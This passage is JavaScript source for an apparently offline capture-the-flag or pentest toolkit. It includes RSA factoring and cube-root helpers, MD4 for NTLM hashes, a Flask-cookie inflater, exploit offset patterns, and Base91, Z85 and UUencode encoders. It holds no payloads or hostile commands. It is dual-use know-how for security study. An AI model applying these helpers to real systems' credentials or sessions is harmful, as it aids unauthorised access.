/* BLACK STROKE v5 — ARSENAL BATCH 2 (Features 1-50: 63 tools, pure JS offline) */
(function () {
  "use strict";

  var TE = new TextEncoder();
  var TD = new TextDecoder("utf-8", { fatal: false });
  function toB(s) { return TE.encode(s); }
  function toS(b) { return TD.decode(b); }
  function b2hex(b, sep) {
    var out = new Array(b.length);
    for (var i = 0; i < b.length; i++) out[i] = ("0" + b[i].toString(16)).slice(-2);
    return out.join(sep || "");
  }
  function hex2b(s) {
    var c = s.replace(/\\x/gi, "").replace(/0x/gi, "").replace(/[\s:,;\-_]/g, "");
    if (!c.length) return new Uint8Array(0);
    if (c.length % 2 || !/^[0-9a-fA-F]+$/.test(c)) throw new Error("Invalid hex string.");
    var u = new Uint8Array(c.length / 2);
    for (var i = 0; i < u.length; i++) u[i] = parseInt(c.substr(i * 2, 2), 16);
    return u;
  }
  function b64eU(b) {
    var bin = "";
    for (var i = 0; i < b.length; i++) bin += String.fromCharCode(b[i]);
    return btoa(bin).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  }
  function b64d(s) {
    var c = s.trim().replace(/\s+/g, "").replace(/-/g, "+").replace(/_/g, "/");
    while (c.length % 4) c += "=";
    var bin = atob(c), u = new Uint8Array(bin.length);
    for (var i = 0; i < bin.length; i++) u[i] = bin.charCodeAt(i);
    return u;
  }
  function rl32(x, n) { return ((x << n) | (x >>> (32 - n))) >>> 0; }
  function rr32(x, n) { return ((x >>> n) | (x << (32 - n))) >>> 0; }
  function parseBI(s) {
    var c = String(s || "").trim().replace(/[,_\s]/g, "");
    if (!c) throw new Error("Empty integer.");
    return BigInt(c);
  }
  function gcdBI(a, b) {
    a = a < 0n ? -a : a; b = b < 0n ? -b : b;
    while (b !== 0n) { var t = a % b; a = b; b = t; }
    return a;
  }
  function egcdBI(a, b) {
    var oR = a, r = b, oS = 1n, s = 0n, oT = 0n, t = 1n;
    while (r !== 0n) {
      var q = oR / r, tmp;
      tmp = oR - q * r; oR = r; r = tmp;
      tmp = oS - q * s; oS = s; s = tmp;
      tmp = oT - q * t; oT = t; t = tmp;
    }
    return { g: oR, x: oS, y: oT };
  }
  function modInvBI(a, m) {
    var mm = ((a % m) + m) % m, e = egcdBI(mm, m);
    if (e.g !== 1n) throw new Error("No modular inverse (gcd != 1).");
    return ((e.x % m) + m) % m;
  }
  function modPowBI(base, exp, mod) {
    if (mod === 1n) return 0n;
    var r = 1n; base = ((base % mod) + mod) % mod;
    while (exp > 0n) {
      if (exp & 1n) r = (r * base) % mod;
      exp >>= 1n;
      base = (base * base) % mod;
    }
    return r;
  }
  function bigSqrt(n) {
    if (n < 0n) return -1n;
    if (n < 2n) return n;
    var x = 1n << BigInt((n.toString(2).length + 1) >> 1);
    while (true) {
      var y = (x + n / x) >> 1n;
      if (y >= x) return x;
      x = y;
    }
  }
  function bigCbrt(n) {
    if (n < 2n) return n;
    var x = 1n << BigInt(Math.ceil(n.toString(2).length / 3));
    while (true) {
      var y = (2n * x + n / (x * x)) / 3n;
      if (y >= x) return x;
      x = y;
    }
  }
  function biToText(m) {
    if (m < 0n) return "";
    var hx = m.toString(16);
    if (hx.length % 2) hx = "0" + hx;
    return toS(hex2b(hx));
  }
  function isPrimeBI(n) {
    if (n < 2n) return false;
    var small = [2n,3n,5n,7n,11n,13n,17n,19n,23n,29n,31n,37n];
    for (var i = 0; i < small.length; i++) {
      if (n === small[i]) return true;
      if (n % small[i] === 0n) return false;
    }
    var d = n - 1n, s = 0;
    while ((d & 1n) === 0n) { d >>= 1n; s++; }
    for (var j = 0; j < small.length; j++) {
      var a = small[j];
      if (a >= n - 1n) continue;
      var x = modPowBI(a, d, n);
      if (x === 1n || x === n - 1n) continue;
      var cont = false;
      for (var r = 1; r < s; r++) {
        x = (x * x) % n;
        if (x === n - 1n) { cont = true; break; }
      }
      if (!cont) return false;
    }
    return true;
  }
  function pollardRho(n, maxSteps) {
    if ((n & 1n) === 0n) return 2n;
    if (n % 3n === 0n) return 3n;
    var cap = maxSteps || 200000, steps = 0;
    for (var c = 1n; c < 12n && steps < cap; c++) {
      var y = 2n, r = 1, q = 1n, m = 64, g = 1n, ys = 2n, x = 2n;
      while (g === 1n && steps < cap) {
        x = y;
        for (var i = 0; i < r; i++) y = (y * y + c) % n;
        var k = 0;
        while (k < r && g === 1n && steps < cap) {
          ys = y;
          var lim = Math.min(m, r - k);
          for (var j = 0; j < lim; j++) {
            y = (y * y + c) % n;
            var diff = x > y ? x - y : y - x;
            q = (q * diff) % n;
            steps++;
          }
          g = gcdBI(q, n);
          k += m;
        }
        r <<= 1;
      }
      if (g === n) {
        do {
          ys = (ys * ys + c) % n;
          var d2 = x > ys ? x - ys : ys - x;
          g = gcdBI(d2, n);
          steps++;
        } while (g === 1n && steps < cap);
      }
      if (g > 1n && g < n) return g;
    }
    return 1n;
  }
  function factorBI(n, maxSteps) {
    var out = {};
    function add(p) { var k = p.toString(); out[k] = (out[k] || 0) + 1; }
    var cur = n < 0n ? -n : n;
    if (cur <= 1n) return { map: out, rem: cur };
    for (var d = 2n; d <= 100000n && d * d <= cur; d += (d === 2n ? 1n : 2n)) {
      while (cur % d === 0n) { add(d); cur /= d; }
    }
    var rem = [];
    var stack = cur > 1n ? [cur] : [];
    var budget = maxSteps || 220000;
    while (stack.length) {
      var v = stack.pop();
      if (v <= 1n) continue;
      if (isPrimeBI(v)) { add(v); continue; }
      var f = pollardRho(v, budget);
      budget = Math.max(20000, budget >> 1);
      if (f > 1n && f < v) { stack.push(f, v / f); }
      else rem.push(v);
    }
    return { map: out, rem: rem };
  }

  /* Pure-JS SHA-256 (for PBKDF2 & JWT HS256 inside ext1) */
  var S256H = [], S256K = [];
  (function () {
    var p = 2;
    while (S256K.length < 64) {
      var pr = true;
      for (var d = 2; d * d <= p; d++) if (p % d === 0) { pr = false; break; }
      if (pr) {
        if (S256H.length < 8) S256H.push(Math.floor((Math.sqrt(p) % 1) * 4294967296) >>> 0);
        S256K.push(Math.floor((Math.cbrt(p) % 1) * 4294967296) >>> 0);
      }
      p++;
    }
  })();
  function sha256B(bytes) {
    var bl = bytes.length * 8, padLen = ((bytes.length + 8) >> 6) * 64 + 64;
    var buf = new Uint8Array(padLen);
    buf.set(bytes); buf[bytes.length] = 0x80;
    var dv = new DataView(buf.buffer);
    dv.setUint32(padLen - 8, Math.floor(bl / 4294967296) >>> 0, false);
    dv.setUint32(padLen - 4, bl >>> 0, false);
    var H = S256H.slice(), w = new Uint32Array(64);
    for (var o = 0; o < padLen; o += 64) {
      for (var j = 0; j < 16; j++) w[j] = dv.getUint32(o + j * 4, false);
      for (var k = 16; k < 64; k++) {
        var s0 = rr32(w[k-15], 7) ^ rr32(w[k-15], 18) ^ (w[k-15] >>> 3);
        var s1 = rr32(w[k-2], 17) ^ rr32(w[k-2], 19) ^ (w[k-2] >>> 10);
        w[k] = (w[k-16] + s0 + w[k-7] + s1) >>> 0;
      }
      var a=H[0],b=H[1],c=H[2],d=H[3],e=H[4],f=H[5],g=H[6],h=H[7];
      for (var i = 0; i < 64; i++) {
        var S1 = rr32(e, 6) ^ rr32(e, 11) ^ rr32(e, 25);
        var ch = (e & f) ^ (~e & g);
        var t1 = (h + S1 + ch + S256K[i] + w[i]) >>> 0;
        var S0 = rr32(a, 2) ^ rr32(a, 13) ^ rr32(a, 22);
        var mj = (a & b) ^ (a & c) ^ (b & c);
        var t2 = (S0 + mj) >>> 0;
        h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
      }
      H[0]=(H[0]+a)>>>0;H[1]=(H[1]+b)>>>0;H[2]=(H[2]+c)>>>0;H[3]=(H[3]+d)>>>0;
      H[4]=(H[4]+e)>>>0;H[5]=(H[5]+f)>>>0;H[6]=(H[6]+g)>>>0;H[7]=(H[7]+h)>>>0;
    }
    var out = new Uint8Array(32), odv = new DataView(out.buffer);
    for (var idx = 0; idx < 8; idx++) odv.setUint32(idx * 4, H[idx], false);
    return out;
  }
  function hmac256B(keyB, msgB) {
    if (keyB.length > 64) keyB = sha256B(keyB);
    var ip = new Uint8Array(64 + msgB.length), op = new Uint8Array(96);
    for (var i = 0; i < 64; i++) { var kb = keyB[i] || 0; ip[i] = kb ^ 0x36; op[i] = kb ^ 0x5c; }
    ip.set(msgB, 64);
    op.set(sha256B(ip), 64);
    return sha256B(op);
  }

  /* Pure-JS SHA-384 & SHA-512 (exact FIPS 180-4 constants via BigInt roots) */
  var M64 = 0xffffffffffffffffn;
  var SHA512_C = null;
  function getSha512C() {
    if (SHA512_C) return SHA512_C;
    var primes = [], p = 2;
    while (primes.length < 80) {
      var pr = true;
      for (var d = 2; d * d <= p; d++) if (p % d === 0) { pr = false; break; }
      if (pr) primes.push(BigInt(p));
      p++;
    }
    var H512 = [], H384 = [], K = [];
    for (var i = 0; i < 8; i++) {
      H512.push(bigSqrt(primes[i] << 128n) & M64);
      H384.push(bigSqrt(primes[i + 8] << 128n) & M64);
    }
    for (var j = 0; j < 80; j++) K.push(bigCbrt(primes[j] << 192n) & M64);
    SHA512_C = { H512: H512, H384: H384, K: K };
    return SHA512_C;
  }
  function rotr64(x, n) { return ((x >> n) | (x << (64n - n))) & M64; }
  function sha512Run(bytes, is384) {
    var C = getSha512C();
    var padLen = Math.ceil((bytes.length + 17) / 128) * 128;
    var buf = new Uint8Array(padLen);
    buf.set(bytes); buf[bytes.length] = 0x80;
    var bitLen = BigInt(bytes.length) * 8n;
    for (var bi = 0; bi < 16; bi++) buf[padLen - 1 - bi] = Number((bitLen >> BigInt(bi * 8)) & 255n);
    var H = (is384 ? C.H384 : C.H512).slice(), K = C.K, w = new Array(80);
    for (var o = 0; o < padLen; o += 128) {
      for (var j = 0; j < 16; j++) {
        var v = 0n;
        for (var q = 0; q < 8; q++) v = (v << 8n) | BigInt(buf[o + j * 8 + q]);
        w[j] = v;
      }
      for (var k = 16; k < 80; k++) {
        var s0 = rotr64(w[k-15], 1n) ^ rotr64(w[k-15], 8n) ^ (w[k-15] >> 7n);
        var s1 = rotr64(w[k-2], 19n) ^ rotr64(w[k-2], 61n) ^ (w[k-2] >> 6n);
        w[k] = (w[k-16] + s0 + w[k-7] + s1) & M64;
      }
      var a=H[0],b=H[1],c=H[2],d=H[3],e=H[4],f=H[5],g=H[6],h=H[7];
      for (var i = 0; i < 80; i++) {
        var S1 = rotr64(e, 14n) ^ rotr64(e, 18n) ^ rotr64(e, 41n);
        var ch = (e & f) ^ ((~e & M64) & g);
        var t1 = (h + S1 + ch + K[i] + w[i]) & M64;
        var S0 = rotr64(a, 28n) ^ rotr64(a, 34n) ^ rotr64(a, 39n);
        var mj = (a & b) ^ (a & c) ^ (b & c);
        var t2 = (S0 + mj) & M64;
        h=g; g=f; f=e; e=(d+t1)&M64; d=c; c=b; b=a; a=(t1+t2)&M64;
      }
      H[0]=(H[0]+a)&M64;H[1]=(H[1]+b)&M64;H[2]=(H[2]+c)&M64;H[3]=(H[3]+d)&M64;
      H[4]=(H[4]+e)&M64;H[5]=(H[5]+f)&M64;H[6]=(H[6]+g)&M64;H[7]=(H[7]+h)&M64;
    }
    var cnt = is384 ? 6 : 8, out = "";
    for (var m = 0; m < cnt; m++) out += ("0000000000000000" + H[m].toString(16)).slice(-16);
    return out;
  }

  /* Pure-JS MD4 (RFC 1320 for NTLM) */
  function md4Hex(bytes) {
    var padLen = Math.ceil((bytes.length + 9) / 64) * 64;
    var buf = new Uint8Array(padLen);
    buf.set(bytes); buf[bytes.length] = 0x80;
    var dv = new DataView(buf.buffer), bl = bytes.length * 8;
    dv.setUint32(padLen - 8, bl >>> 0, true);
    dv.setUint32(padLen - 4, Math.floor(bl / 4294967296) >>> 0, true);
    var A = 0x67452301, B = 0xefcdab89, C = 0x98badcfe, D = 0x10325476;
    var r2i = [0,4,8,12,1,5,9,13,2,6,10,14,3,7,11,15];
    var r3i = [0,8,4,12,2,10,6,14,1,9,5,13,3,11,7,15];
    var r1s = [3,7,11,19], r2s = [3,5,9,13], r3s = [3,9,11,15];
    for (var o = 0; o < padLen; o += 64) {
      var w = new Uint32Array(16);
      for (var j = 0; j < 16; j++) w[j] = dv.getUint32(o + j * 4, true);
      var a = A, b = B, c = C, d = D, i, t;
      for (i = 0; i < 16; i++) {
        t = rl32((a + ((b & c) | (~b & d)) + w[i]) >>> 0, r1s[i & 3]);
        a = d; d = c; c = b; b = t;
      }
      for (i = 0; i < 16; i++) {
        t = rl32((a + ((b & c) | (b & d) | (c & d)) + w[r2i[i]] + 0x5a827999) >>> 0, r2s[i & 3]);
        a = d; d = c; c = b; b = t;
      }
      for (i = 0; i < 16; i++) {
        t = rl32((a + (b ^ c ^ d) + w[r3i[i]] + 0x6ed9eba1) >>> 0, r3s[i & 3]);
        a = d; d = c; c = b; b = t;
      }
      A = (A + a) >>> 0; B = (B + b) >>> 0; C = (C + c) >>> 0; D = (D + d) >>> 0;
    }
    var out = new Uint8Array(16), odv = new DataView(out.buffer);
    odv.setUint32(0, A, true); odv.setUint32(4, B, true); odv.setUint32(8, C, true); odv.setUint32(12, D, true);
    return b2hex(out);
  }

  /* Pure-JS RFC 1951/1950 Zlib Inflate (for Flask .eJw... cookies, capped 256KB) */
  function zlibInflate(input) {
    var pos = 0;
    if (input.length >= 2) {
      var cmf = input[0], flg = input[1];
      if ((cmf & 15) === 8 && ((cmf * 256 + flg) % 31 === 0) && !(flg & 32)) pos = 2;
    }
    var bitbuf = 0, bitcnt = 0;
    function bits(n) {
      while (bitcnt < n) {
        if (pos >= input.length) throw new Error("Unexpected end of deflate stream.");
        bitbuf |= input[pos++] << bitcnt;
        bitcnt += 8;
      }
      var v = bitbuf & ((1 << n) - 1);
      bitbuf >>>= n; bitcnt -= n;
      return v;
    }
    function buildTree(lens) {
      var maxL = 0, i;
      for (i = 0; i < lens.length; i++) if (lens[i] > maxL) maxL = lens[i];
      if (!maxL) return [];
      var bl = new Array(maxL + 1).fill(0);
      for (i = 0; i < lens.length; i++) if (lens[i]) bl[lens[i]]++;
      var nc = new Array(maxL + 1).fill(0), code = 0;
      for (i = 1; i <= maxL; i++) { code = (code + bl[i - 1]) << 1; nc[i] = code; }
      var root = [];
      for (var sym = 0; sym < lens.length; sym++) {
        var L = lens[sym];
        if (!L) continue;
        var c = nc[L]++, node = root;
        for (var b = L - 1; b >= 0; b--) {
          var bt = (c >>> b) & 1;
          if (b === 0) node[bt] = sym;
          else { if (!Array.isArray(node[bt])) node[bt] = []; node = node[bt]; }
        }
      }
      return root;
    }
    function decSym(tree) {
      var node = tree;
      while (Array.isArray(node)) {
        node = node[bits(1)];
        if (node === undefined) throw new Error("Invalid Huffman code.");
      }
      return node;
    }
    var LBASE = [3,4,5,6,7,8,9,10,11,13,15,17,19,23,27,31,35,43,51,59,67,83,99,115,131,163,195,227,258];
    var LEXT  = [0,0,0,0,0,0,0,0,1,1,1,1,2,2,2,2,3,3,3,3,4,4,4,4,5,5,5,5,0];
    var DBASE = [1,2,3,4,5,7,9,13,17,25,33,49,65,97,129,193,257,385,513,769,1025,1537,2049,3073,4097,6145,8193,12289,16385,24577];
    var DEXT  = [0,0,0,0,1,1,2,2,3,3,4,4,5,5,6,6,7,7,8,8,9,9,10,10,11,11,12,12,13,13];
    var CLORD = [16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15];
    var out = [], bfinal = 0;
    while (!bfinal) {
      bfinal = bits(1);
      var btype = bits(2);
      if (btype === 0) {
        bitbuf = 0; bitcnt = 0;
        if (pos + 4 > input.length) throw new Error("Truncated stored block.");
        var len = input[pos] | (input[pos + 1] << 8); pos += 4;
        for (var u = 0; u < len; u++) out.push(input[pos++]);
      } else if (btype === 1 || btype === 2) {
        var litT, dstT;
        if (btype === 1) {
          var fl = new Array(288), fd = new Array(32).fill(5);
          for (var i = 0; i < 288; i++) fl[i] = i < 144 ? 8 : i < 256 ? 9 : i < 280 ? 7 : 8;
          litT = buildTree(fl); dstT = buildTree(fd);
        } else {
          var hlit = bits(5) + 257, hdist = bits(5) + 1, hclen = bits(4) + 4;
          var cl = new Array(19).fill(0);
          for (var ci = 0; ci < hclen; ci++) cl[CLORD[ci]] = bits(3);
          var clT = buildTree(cl), lens = [];
          while (lens.length < hlit + hdist) {
            var s = decSym(clT);
            if (s < 16) lens.push(s);
            else if (s === 16) {
              var rp = 3 + bits(2), pv = lens[lens.length - 1] || 0;
              while (rp--) lens.push(pv);
            } else if (s === 17) {
              var z1 = 3 + bits(3); while (z1--) lens.push(0);
            } else {
              var z2 = 11 + bits(7); while (z2--) lens.push(0);
            }
          }
          litT = buildTree(lens.slice(0, hlit));
          dstT = buildTree(lens.slice(hlit));
        }
        while (true) {
          var sym = decSym(litT);
          if (sym < 256) out.push(sym);
          else if (sym === 256) break;
          else {
            var li = sym - 257;
            var ml = LBASE[li] + bits(LEXT[li]);
            var di = decSym(dstT);
            var md = DBASE[di] + bits(DEXT[di]);
            for (var cp = 0; cp < ml; cp++) out.push(out[out.length - md]);
          }
          if (out.length > 262144) throw new Error("Inflate safety cap (256KB) reached.");
        }
      } else throw new Error("Invalid deflate block type.");
    }
    return new Uint8Array(out);
  }

  /* Shared constants & helpers */
  var B91 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!#$%&()*+,./:;<=>?@[]^_`{|}~"';
  var Z85 = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#';
  var RFC85 = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz!#$%&()*+-;<=>?@^_`{|}~';
  var XXA = '+-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz';
  var B32X = '0123456789ABCDEFGHIJKLMNOPQRSTUV';
  var CROCK = '0123456789ABCDEFGHJKMNPQRSTVWXYZ';
  var BRAILLE = {
    a:"\u2801",b:"\u2803",c:"\u2809",d:"\u2819",e:"\u2811",f:"\u280b",g:"\u281b",h:"\u2813",i:"\u280a",j:"\u281a",
    k:"\u2805",l:"\u2807",m:"\u280d",n:"\u281d",o:"\u2815",p:"\u280f",q:"\u281f",r:"\u2817",s:"\u280e",t:"\u281e",
    u:"\u2825",v:"\u2827",w:"\u283a",x:"\u282d",y:"\u283d",z:"\u2835"," ":" ",
    ",":"\u2802",";":"\u2806",":":"\u2812",".":"\u2832","!":"\u2816","?":"\u2826","-":"\u2824","'":"\u2804"
  };
  var BRAILLE_R = {}; Object.keys(BRAILLE).forEach(function (k) { if (k !== " ") BRAILLE_R[BRAILLE[k]] = k; });
  var BDIG = "jabcdefghi";
  var NATO = {
    A:"Alfa",B:"Bravo",C:"Charlie",D:"Delta",E:"Echo",F:"Foxtrot",G:"Golf",H:"Hotel",I:"India",J:"Juliett",
    K:"Kilo",L:"Lima",M:"Mike",N:"November",O:"Oscar",P:"Papa",Q:"Quebec",R:"Romeo",S:"Sierra",T:"Tango",
    U:"Uniform",V:"Victor",W:"Whiskey",X:"X-ray",Y:"Yankee",Z:"Zulu",
    "0":"Zero","1":"One","2":"Two","3":"Three","4":"Four","5":"Five","6":"Six","7":"Seven","8":"Eight","9":"Nine"
  };
  var NATO_R = { alpha:"A", juliet:"J", xray:"X", niner:"9" };
  Object.keys(NATO).forEach(function (k) { NATO_R[NATO[k].toLowerCase()] = k; });
  var T9 = { "2":"ABC","3":"DEF","4":"GHI","5":"JKL","6":"MNO","7":"PQRS","8":"TUV","9":"WXYZ","0":" ","1":".,?!" };
  var ENG_FREQ = [8.17,1.49,2.78,4.25,12.7,2.23,2.02,6.09,6.97,0.15,0.77,4.03,2.41,6.75,7.51,1.93,0.10,5.99,6.33,9.06,2.76,0.98,2.36,0.15,1.97,0.07];

  function chi2Eng(s) {
    var cnt = new Array(26).fill(0), tot = 0;
    for (var i = 0; i < s.length; i++) {
      var c = s.charCodeAt(i);
      if (c >= 65 && c <= 90) { cnt[c - 65]++; tot++; }
      else if (c >= 97 && c <= 122) { cnt[c - 97]++; tot++; }
    }
    if (!tot) return 1e9;
    var sum = 0;
    for (var j = 0; j < 26; j++) {
      var exp = tot * ENG_FREQ[j] / 100;
      sum += ((cnt[j] - exp) * (cnt[j] - exp)) / exp;
    }
    return sum;
  }
  function buildSquare(key, mergeKC) {
    var src = ((key || "").toUpperCase() + "ABCDEFGHIJKLMNOPQRSTUVWXYZ").replace(/[^A-Z]/g, "");
    var seen = {}, sq = "";
    for (var i = 0; i < src.length; i++) {
      var ch = src[i];
      if (mergeKC && ch === "K") ch = "C";
      if (!mergeKC && ch === "J") ch = "I";
      if (!seen[ch]) { seen[ch] = true; sq += ch; }
    }
    return sq;
  }
  function colOrder(key) {
    var k = (key || "KEY").toUpperCase();
    return k.split("").map(function (c, i) { return { c: c, i: i }; })
      .sort(function (a, b) { return a.c === b.c ? a.i - b.i : (a.c < b.c ? -1 : 1); })
      .map(function (x) { return x.i; });
  }
  function punyEncLabel(label) {
    var cps = Array.from(label, function (ch) { return ch.codePointAt(0); });
    if (cps.every(function (c) { return c < 128; })) return label;
    var out = [], basic = 0;
    cps.forEach(function (c) { if (c < 128) { out.push(String.fromCharCode(c)); basic++; } });
    var h = basic, b = basic, n = 128, delta = 0, bias = 72;
    if (b > 0) out.push("-");
    function adapt(d, np, first) {
      d = first ? Math.floor(d / 700) : (d >> 1);
      d += Math.floor(d / np);
      var k = 0;
      while (d > 455) { d = Math.floor(d / 35); k += 36; }
      return Math.floor(k + (36 * d) / (d + 38));
    }
    function d2b(d) { return String.fromCharCode(d < 26 ? d + 97 : d + 22); }
    while (h < cps.length) {
      var m = 0x10ffff;
      cps.forEach(function (c) { if (c >= n && c < m) m = c; });
      delta += (m - n) * (h + 1); n = m;
      for (var i = 0; i < cps.length; i++) {
        var c = cps[i];
        if (c < n) delta++;
        if (c === n) {
          var q = delta;
          for (var k = 36; ; k += 36) {
            var t = k <= bias ? 1 : (k >= bias + 26 ? 26 : k - bias);
            if (q < t) break;
            out.push(d2b(t + ((q - t) % (36 - t))));
            q = Math.floor((q - t) / (36 - t));
          }
          out.push(d2b(q));
          bias = adapt(delta, h + 1, h === b);
          delta = 0; h++;
        }
      }
      delta++; n++;
    }
    return "xn--" + out.join("");
  }
  function punyDecLabel(label) {
    if (!/^xn--/i.test(label)) return label;
    var s = label.slice(4), out = [], delim = s.lastIndexOf("-");
    if (delim > 0) {
      for (var i = 0; i < delim; i++) out.push(s.charCodeAt(i));
    }
    var pos = delim > 0 ? delim + 1 : 0, n = 128, idx = 0, bias = 72;
    function adapt(d, np, first) {
      d = first ? Math.floor(d / 700) : (d >> 1);
      d += Math.floor(d / np);
      var k = 0;
      while (d > 455) { d = Math.floor(d / 35); k += 36; }
      return Math.floor(k + (36 * d) / (d + 38));
    }
    function b2d(cp) {
      if (cp >= 48 && cp <= 57) return cp - 22;
      if (cp >= 65 && cp <= 90) return cp - 65;
      if (cp >= 97 && cp <= 122) return cp - 97;
      throw new Error("Invalid Punycode digit.");
    }
    while (pos < s.length) {
      var old = idx, w = 1;
      for (var k = 36; ; k += 36) {
        if (pos >= s.length) throw new Error("Truncated Punycode.");
        var dig = b2d(s.charCodeAt(pos++));
        idx += dig * w;
        var t = k <= bias ? 1 : (k >= bias + 26 ? 26 : k - bias);
        if (dig < t) break;
        w *= (36 - t);
      }
      var len = out.length + 1;
      bias = adapt(idx - old, len, old === 0);
      n += Math.floor(idx / len);
      idx %= len;
      out.splice(idx++, 0, n);
    }
    return String.fromCodePoint.apply(null, out);
  }
  function cyclicMsf(len) {
    var out = [], A = "ABCDEFGHIJKLMNOPQRSTUVWXYZ", a = "abcdefghijklmnopqrstuvwxyz", d = "0123456789";
    for (var i = 0; i < 26 && out.length < len; i++)
      for (var j = 0; j < 26 && out.length < len; j++)
        for (var k = 0; k < 10 && out.length < len; k++)
          out.push(A[i], a[j], d[k]);
    return out.join("").slice(0, len);
  }
  function cyclicPwn(len) {
    var k = 26, n = 4, a = new Array(k * n).fill(0), seq = [];
    (function db(t, p) {
      if (seq.length >= len) return;
      if (t > n) {
        if (n % p === 0) for (var i = 1; i <= p && seq.length < len; i++) seq.push(a[i]);
      } else {
        a[t] = a[t - p]; db(t + 1, p);
        for (var j = a[t - p] + 1; j < k && seq.length < len; j++) { a[t] = j; db(t + 1, t); }
      }
    })(1, 1);
    return seq.map(function (x) { return String.fromCharCode(97 + x); }).join("");
  }
  function shellTokenize(str) {
    var clean = str.replace(/\\\r?\n/g, " "), tokens = [], cur = "", q = "", has = false;
    for (var i = 0; i < clean.length; i++) {
      var ch = clean[i];
      if (q) {
        if (ch === q) q = "";
        else if (q === '"' && ch === "\\" && i + 1 < clean.length) cur += clean[++i];
        else cur += ch;
      } else if (ch === "'" || ch === '"') { q = ch; has = true; }
      else if (/\s/.test(ch)) { if (has || cur) { tokens.push(cur); cur = ""; has = false; } }
      else if (ch === "\\" && i + 1 < clean.length) { cur += clean[++i]; has = true; }
      else { cur += ch; has = true; }
    }
    if (has || cur) tokens.push(cur);
    return tokens;
  }

  /* ---------- 63 Brand-New Tools Covering Features 1-50 ---------- */
  var EXT1 = [
    /* A. EXTRA ENCODINGS & STEGO (1-12) */
    { id:"b91e", cat:"ENCODINGS+", name:"Base91 Encode", desc:"basE91 binary-to-text codec.", fn:function(s){
      var bytes=toB(s),b=0,n=0,out="";
      for(var i=0;i<bytes.length;i++){
        b|=bytes[i]<<n; n+=8;
        if(n>13){var v=b&8191;if(v>88){b>>=13;n-=13;}else{v=b&16383;b>>=14;n-=14;}out+=B91[v%91]+B91[Math.floor(v/91)];}
      }
      if(n){out+=B91[b%91];if(n>7||b>90)out+=B91[Math.floor(b/91)];}
      return out;
    }},
    { id:"b91d", cat:"ENCODINGS+", name:"Base91 Decode", desc:"basE91 text to UTF-8.", fn:function(s){
      var v=-1,b=0,n=0,out=[];
      for(var i=0;i<s.length;i++){
        var c=B91.indexOf(s[i]);if(c<0)continue;
        if(v<0)v=c;else{v+=c*91;b|=v<<n;n+=(v&8191)>88?13:14;while(n>7){out.push(b&255);b>>=8;n-=8;}v=-1;}
      }
      if(v>=0)out.push((b|(v<<n))&255);
      return toS(new Uint8Array(out));
    }},
    { id:"z85e", cat:"ENCODINGS+", name:"Z85 / RFC1924 Encode", desc:"ZeroMQ Z85 (key: rfc1924 for IPv6 alphabet).", keyLabel:"Variant (blank=z85, rfc1924)", keyDef:"", fn:function(s,k){
      var alph=(k||"").trim().toLowerCase()==="rfc1924"?RFC85:Z85;
      var raw=toB(s),pad=(4-(raw.length%4))%4,buf=new Uint8Array(raw.length+pad);buf.set(raw);
      var out="";
      for(var i=0;i<buf.length;i+=4){
        var v=(((buf[i]<<24)|(buf[i+1]<<16)|(buf[i+2]<<8)|buf[i+3])>>>0),ch=new Array(5);
        for(var j=4;j>=0;j--){ch[j]=alph[v%85];v=Math.floor(v/85);}
        out+=ch.join("");
      }
      return pad?(out+"\n\n[Note: zero-padded "+pad+" byte(s) to multiple of 4]"):out;
    }},
    { id:"z85d", cat:"ENCODINGS+", name:"Z85 / RFC1924 Decode", desc:"ZeroMQ Z85 (key: rfc1924 for IPv6 alphabet).", keyLabel:"Variant (blank=z85, rfc1924)", keyDef:"", fn:function(s,k){
      var alph=(k||"").trim().toLowerCase()==="rfc1924"?RFC85:Z85,c=s.trim().replace(/\s+/g,"");
      if(c.length%5)throw new Error("Z85/RFC1924 length must be a multiple of 5.");
      var out=[];
      for(var i=0;i<c.length;i+=5){
        var v=0;
        for(var j=0;j<5;j++){var d=alph.indexOf(c[i+j]);if(d<0)throw new Error("Bad char: "+c[i+j]);v=v*85+d;}
        if(v>4294967295)throw new Error("Overflow in 5-char block.");
        out.push((v>>>24)&255,(v>>>16)&255,(v>>>8)&255,v&255);
      }
      return toS(new Uint8Array(out));
    }},
    { id:"uue", cat:"ENCODINGS+", name:"UUencode", desc:"Classic Unix UUencode (45-byte lines).", keyLabel:"Filename (optional)", keyDef:"data.bin", fn:function(s,k){
      var b=toB(s),lines=["begin 644 "+((k||"data.bin").trim())];
      function ch(x){x&=63;return x===0?"`":String.fromCharCode(x+32);}
      for(var i=0;i<b.length;i+=45){
        var sl=b.slice(i,i+45),ln=ch(sl.length);
        for(var j=0;j<sl.length;j+=3){
          var n=((sl[j]||0)<<16)|((sl[j+1]||0)<<8)|(sl[j+2]||0);
          ln+=ch(n>>>18)+ch(n>>>12)+ch(n>>>6)+ch(n);
        }
        lines.push(ln);
      }
      lines.push("`","end");
      return lines.join("\n");
    }},
    { id:"uud", cat:"ENCODINGS+", name:"UUdecode", desc:"Decode Unix UUencoded blocks.", fn:function(s){
      var out=[],lines=s.split(/\r?\n/);
      lines.forEach(function(ln){
        if(!ln||/^begin\s/i.test(ln)||/^end$/i.test(ln.trim())||ln==="`")return;
        var len=(ln.charCodeAt(0)===96?0:(ln.charCodeAt(0)-32)&63);if(!len)return;
        var got=[];
        for(var i=1;i<ln.length&&got.length<len;i+=4){
          var c0=ln.charCodeAt(i)===96?0:(ln.charCodeAt(i)-32)&63;
          var c1=i+1<ln.length?(ln.charCodeAt(i+1)===96?0:(ln.charCodeAt(i+1)-32)&63):0;
          var c2=i+2<ln.length?(ln.charCodeAt(i+2)===96?0:(ln.charCodeAt(i+2)-32)&63):0;
          var c3=i+3<ln.length?(ln.charCodeAt(i+3)===96?0:(ln.charCodeAt(i+3)-32)&63):0;
          var v=(c0<<18)|(c1<<12)|(c2<<6)|c3;
          got.push((v>>>16)&255,(v>>>8)&255,v&255);
        }
        for(var j=0;j<len&&j<got.length;j++)out.push(got[j]);
      });
      return toS(new Uint8Array(out));
    }},
